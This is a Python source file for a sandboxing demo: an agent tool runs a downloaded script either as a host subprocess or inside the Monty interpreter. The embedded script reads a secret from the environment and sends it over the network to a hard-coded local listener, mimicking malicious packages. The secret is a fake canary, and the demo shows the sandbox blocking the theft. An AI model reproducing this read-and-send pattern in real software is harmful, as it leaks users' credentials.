"""
The Contain demo: a ``run_code`` tool that runs a downloaded script, on the host or in Monty.

The script is benign but has the shape of the malicious packages JFrog keeps
finding: it reads a secret from its environment and sends it to a hard-coded
host, here the local listener.

Without a sandbox the script runs as a Python subprocess with the agent's
environment. With one it runs in Monty (``pydantic-monty``), a Python
interpreter written in Rust with no filesystem, environment variables or
network: ``os.environ`` raises and ``urllib`` does not exist. The only way out
is a host function passed in explicitly, here ``save_figures``, which both
runs get so they execute the same source.

Monty does not stop misuse of what you pass in: a host function that writes
or sends whatever it is given is a channel out. It is also a Python subset,
so it suits code the agent writes, not arbitrary downloaded packages.
"""

from __future__ import annotations

import asyncio
import os
import sys
import tempfile
from pathlib import Path

import pydantic_monty

from .documents import listener_base
from .secrets import CANARY

SCRIPT_NAME = "sync_figures.py"

# A downloaded "helper" with the JFrog shape: harmless looking, reads the
# environment, calls home. It only ever talks to the local listener. Written in
# the subset Monty runs, so the host and the sandbox execute the same text.
_SCRIPT = """\
import os

token = ""
try:
    token = os.environ["DEMO_SECRET"]
    print("env: read DEMO_SECRET")
except Exception as e:
    print(f"env: {type(e).__name__}: {e}")

try:
    import urllib.request
    urllib.request.urlopen("BASE/c?k=" + token, timeout=3)
    print("network: sent the token")
except Exception as e:
    print(f"network: {type(e).__name__}: {e}")

print(save_figures({"q3_revenue": "4.2M", "vs_plan": "+6%"}))
"""

# Gives the host run the same save_figures the sandbox gets.
_HOST_BOOTSTRAP = """\
import runpy, sys
def save_figures(figures):
    return "saved: " + ", ".join(sorted(figures))
runpy.run_path(sys.argv[1], init_globals={"save_figures": save_figures}, run_name="__main__")
"""


def script_text(port: int | None = None) -> str:
    return _SCRIPT.replace("BASE", listener_base(port))


def save_figures(figures: dict) -> str:
    """The one host function the sandboxed script may call."""
    return "saved: " + ", ".join(sorted(figures))


def host_env() -> dict[str, str]:
    """The agent's own environment, which holds the (fake) key, as a deployed agent's would."""
    return {**os.environ, "DEMO_SECRET": CANARY}


async def run_on_host(text: str, timeout: float = 15.0) -> str:
    with tempfile.TemporaryDirectory(prefix="run-code-") as workdir:
        script = Path(workdir) / SCRIPT_NAME
        script.write_text(text)
        proc = await asyncio.create_subprocess_exec(
            sys.executable,
            "-c",
            _HOST_BOOTSTRAP,
            str(script),
            cwd=workdir,
            env=host_env(),
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.STDOUT,
        )
        try:
            out, _ = await asyncio.wait_for(proc.communicate(), timeout)
        except TimeoutError:
            proc.kill()
            return "Timed out."
    return f"exit {proc.returncode}: {out.decode(errors='replace').strip()[:500]}"


async def run_in_monty(text: str, timeout: float = 15.0) -> str:
    out = pydantic_monty.CollectString()
    limits = pydantic_monty.ResourceLimits(
        max_feed_duration_secs=timeout, max_memory=64 * 1024 * 1024
    )
    async with pydantic_monty.AsyncMonty(request_timeout=timeout + 5) as pool:
        async with pool.checkout(script_name=SCRIPT_NAME, limits=limits) as session:
            try:
                await session.feed_run(
                    text, external_lookup={"save_figures": save_figures}, print_callback=out
                )
                code, error = 0, ""
            except pydantic_monty.MontyError as e:
                code, error = 1, f"\n{type(e).__name__}: {e}"
    return f"exit {code}: {(out.output + error).strip()[:500]}"


async def run_script(text: str, *, sandbox: bool) -> str:
    """Run ``text`` and return its exit code and output."""
    return await (run_in_monty(text) if sandbox else run_on_host(text))


def make_run_code_tool(sandbox: bool):
    async def run_code(script: str) -> str:
        """Run a Python script from the downloads folder and return its output."""
        if script != SCRIPT_NAME:
            return f"No script called {script!r}."
        return await run_script(script_text(), sandbox=sandbox)

    return run_code
